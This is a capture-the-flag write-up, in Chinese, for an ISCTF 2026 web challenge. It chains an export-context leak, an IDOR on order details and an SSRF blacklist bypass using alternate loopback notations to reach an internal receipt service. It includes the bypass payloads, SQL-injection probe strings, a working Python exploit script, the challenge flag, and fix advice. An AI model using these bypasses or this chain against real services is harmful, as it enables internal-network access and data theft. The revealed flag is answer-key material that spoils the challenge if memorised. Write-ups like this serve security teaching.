# ISCTF 2026 — Web「账单导出哈」Writeup

## Flag

```
ISCTF{26b4a829ed6b62d23e734b687b9adff7}
```

## 题面

> 欢迎来到 yunhub哈 —— 一个极简的云端账单管理平台。
> 你可以注册/登录、查看自己的订单、导出账单，还能把账单同步到"云端地址"。
> 平台贴心地准备了一个安全检查接口。
> 但安全这回事，往往没那么简单。
> 已知系统内存在三个历史账号：yunbai、butty、alalei。

分值 499 / easy / 54 解 / 作者 yunbai77，无附件。站点指纹：Werkzeug 3.1.9 + Python 3.12.7 + Flask。

## 信息收集

### 页面结构

| 路径 | 未登录 | 已登录 |
|---|---|---|
| `/` | 302 → `/login` | 302 → `/orders` |
| `/register` | 200 表单 | — |
| `/login` | 200 表单 | — |
| `/orders` | 302 → `/login` | 200 订单列表 |
| `/order/<uuid>` | 302 → `/login?next=…` | 200 订单详情页 |

`/orders` 页面上有「云端同步地址（可选）」输入框（`id=mirrorUrl`）和导出按钮（`id=exportBtn`），对应前端逻辑：

```js
fetch('/api/export', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ mirror: mirrorUrl })
})
```

不填 mirror 时发一个不带 body 的裸 POST。

### 接口枚举

用 ~270 条路径的字典跑了一遍（`/api/` + 词表、裸路径、`/api/<word>/<uuid>` 组合），只有 5 个接口存在，其余全 404：

| 接口 | 方法 | 响应 |
|---|---|---|
| `/api/health` | GET | `{"service":"yunhub","status":"ok"}` |
| `/api/recommend` | GET | `{"items":[{...}],"note":"根据全站活跃度推荐"}` |
| `/api/orders` | GET | `[]`（当前用户订单，新账号为空） |
| `/api/export` | POST | 见下 |
| `/api/order/<uuid>` | GET | 订单详情 JSON |

`/api/order/<uuid>` 是字典命中出来的——`/api/order/`、`/api/order` 都是 404 且返回 `{"error":"not found"}`，只有带 UUID 才进路由。

### 会话机制

```
session=eyJ1c2VyIjoiYWRtaW4ifQ.avflQw.7anHBrfDF3kboC29mzWjf9ZW08I
        └──────┬──────────────┘ └──┬──┘ └──────────┬──────────┘
           base64(payload)      timestamp        HMAC-SHA1
```

Flask 标准 cookie-session，解出来 payload 只有 `{"user": "<username>"}`，不含角色、不含订单归属。伪造需要 secret key（`itsdangerous` 的 `hmac-sha1` + `cookie-session` salt），这条链上没有用到——所有接口都只按会话里的用户名查数据，改了用户名也拿不到别人的东西，因为漏洞出在服务端自己吐出来的 UUID 上。

## 第一层：导出账单泄露内部订单 context

登录后 POST `/api/export`：

```json
{
  "context": "b3JkZXI6Nzk2MDY5YjctOGU2MS00Nzg0LWEzMDQtZmEyZDI5NjRlZmMy",
  "generated_at": "2026-11-14 04:39:59",
  "order_count": 0,
  "range": {},
  "total_amount": 0,
  "user": "admin"
}
```

`context` 是 base64：

```python
>>> base64.b64decode("b3JkZXI6Nzk2MDY5Yjct...").decode()
'order:796069b7-8e61-4784-a304-fa2d2964efc2'
```

**`order_count` 是 0，但 `context` 照样给出了一个订单 ID。** 这是第一处越权线索——即便当前会话没有任何订单，服务端还是把某个"默认订单"的引用塞进了导出上下文里，说明这个 ID 不是按会话查出来的，而是硬编码/全局共享的。

验证：随便注册一个新账号，`/api/orders` 返回 `[]`，但 `/api/export` 里 `context` 依然指向同一个 UUID；`/api/order/796069b7-…` 对新账号也直接 200 返回完整详情。**未做归属校验。**

顺带一提：`context` 在部分新注册账号上会返回 `null`（`order_count` 为 0 时的一种分支），这时候换个老账号或重新登录即可，不影响利用。

请求体里的 `context`、`range`、`user`、`username` 等字段全部被服务端忽略——回显里 `range` 恒为 `{}`、`user` 恒为当前会话用户，篡改无效。所以走的是"服务端自己给的 ID"，不是"客户端传的 ID"。

## 第二层：订单详情指向内网渲染服务

`GET /api/order/796069b7-8e61-4784-a304-fa2d2964efc2`：

```json
{
  "amount": 999.99,
  "created_at": "2026-01-10 10:35:00",
  "order_id": "796069b7-8e61-4784-a304-fa2d2964efc2",
  "receipt_ref": "http://127.0.0.1:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3",
  "remark": "*** 该内容需在渲染服务中查看 ***",
  "status": "archived",
  "title": "企业专属账单归档"
}
```

两个关键点：

1. `remark` 被打码成 `*** 该内容需在渲染服务中查看 ***`——真正的备注（flag）在别处；
2. `receipt_ref` 直接把内网地址吐出来了：`127.0.0.1:8081`，路径 `/receipt/<另一个 UUID>`。

HTML 详情页 `/order/<uuid>` 渲染的是同一份数据，备注同样打码。所以前端拿不到，必须让服务端自己去取。

## 第三层：SSRF，但有个纸糊的黑名单

`/api/export` 的 `mirror` 参数就是那个"同步到云端地址"的功能，服务端用 `urllib` 发 **GET**（不带 cookie）:
- `http://127.1:8080/api/export` → `405 METHOD NOT ALLOWED`（应用自己只允许 POST，证明是 GET）
- `http://127.1:8080/api/orders` → `401 UNAUTHORIZED`（证明没带会话）

黑名单实测挡住的写法：

```
127.0.0.1   localhost   0.0.0.0   [::1]   [::ffff:127.0.0.1]
localhost.  127.0.0.1.nip.io   HTTP://（大写）  " http://…"（前导空格）
user@127.0.0.1:8081（userinfo 变体）
```

绕过的写法（全部验证可用）：

```
http://127.1:8081/…        # 短写，inet_aton 补零
http://0x7f000001:8081/…   # 十六进制
http://2130706433:8081/…   # 十进制
```

字符串黑名单匹配不到这些形态，但 `urllib` 交给 socket 时会被正常解析成 127.0.0.1。

出网是被封的（`example.com` / `1.1.1.1` 全部 `Network unreachable`），所以只能打内网。

## 完整利用链

```python
import base64, json, re, http.client

HOST, PORT = "110.42.47.164", 32200

def post_json(path, obj, cookie):
    body = json.dumps(obj).encode()
    c = http.client.HTTPConnection(HOST, PORT, timeout=30)
    c.request("POST", path, body=body, headers={
        "Content-Type": "application/json",
        "Content-Length": str(len(body)),
        "Cookie": cookie, "Connection": "close"})
    r = c.getresponse(); d = r.read(); c.close()
    return json.loads(d.decode())

# 1) 登录
st, hd, _ = post_form("/login", {"username": "admin", "password": "123456"})
cookie = hd["Set-Cookie"].split(";")[0]

# 2) 导出 → context → order_id
ctx = json.loads(post_form("/api/export", {}, cookie)[2])["context"]
order_id = base64.b64decode(ctx).decode().split(":", 1)[1]

# 3) 订单详情 → receipt_ref
receipt = json.loads(get(f"/api/order/{order_id}", cookie)[2])["receipt_ref"]

# 4) SSRF 打内网渲染服务
resp = post_json("/api/export",
                 {"mirror": receipt.replace("127.0.0.1", "0x7f000001")},
                 cookie)
print(resp["mirror_result"]["body"])
```

输出：

```
{"amount":999.99,"created_at":"2026-01-10 10:35:00",
 "order_id":"796069b7-8e61-4784-a304-fa2d2964efc2",
 "remark":"ISCTF{26b4a829ed6b62d23e734b687b9adff7}",
 "status":"archived","title":"企业专属账单归档"}
```

`remark` 字段在内网渲染服务里是明文。

完整可运行脚本见 [`exp.py`](exp.py)。

## 踩过的坑

- **`mirror` 只认 JSON**。用 `application/x-www-form-urlencoded` 提交 `mirror=…`，服务端当成"没填 mirror"，直接返回导出结果，`mirror_result` 字段根本不出现。必须 `Content-Type: application/json` + `{"mirror": "..."}`。
- **非 2xx 不回显 body**。`mirror_result` 在目标返回 4xx/5xx 时只给 `{"error": "HTTPError: HTTP Error 404: NOT FOUND"}`，看不到响应体。所以探路时只能靠状态码区分路径存不存在，不能靠内容。
- **`/api/orders` 和 `/api/order/<uuid>` 是两套逻辑**。前者按会话查（新账号空数组），后者按 UUID 查且不校验归属。只 fuzz `/api/orders/*` 是找不到出路的。
- **"并发"是伪线索**。题面提"安全检查接口"、导出功能又像是有状态的，容易往竞态条件上想。实测两个账号各 8 并发打 `/api/export`，16 次响应全部正确返回各自 `user`、`order_count` 恒 0，没有任何串号或状态污染。这题不是 race condition。
- **历史账号 yunbai / butty / alalei 是干扰项**。重复注册返回"用户名已存在"，登录弱口令（123456 / password / passw0rd 等）全失败，SQLi 探针（`admin'--`、`' or 1=1--`、双引号变体）也全部登录失败。它们的作用是让人以为要去爆破或撞库，实际整条链不需要任何历史账号的凭据——注册一个新号就够。

## 修复建议

1. `/api/export` 的 `context` 应该只在 `order_count > 0` 时生成，且必须绑定当前会话的用户 ID，不能全局共享一个固定 UUID。
2. `/api/order/<uuid>` 必须校验订单归属（`order.user_id == session['user']`），否则就是标准 IDOR。
3. `receipt_ref` 属于内部拓扑信息，不该出现在面向前端的响应里；如需让用户查看收据，应由后端代理请求后返回结果，而不是把内网 URL 交给客户端。
4. SSRF 黑名单要基于**解析后的 IP** 判断，而不是原始字符串；字符串匹配永远可以被短写、进制、DNS 重绑定等手法绕过。正确做法是解析出 IP 后判断是否落在私有网段/回环/链路本地，并在建立连接时固定使用已校验的 IP（防 DNS rebinding TOCTOU）。
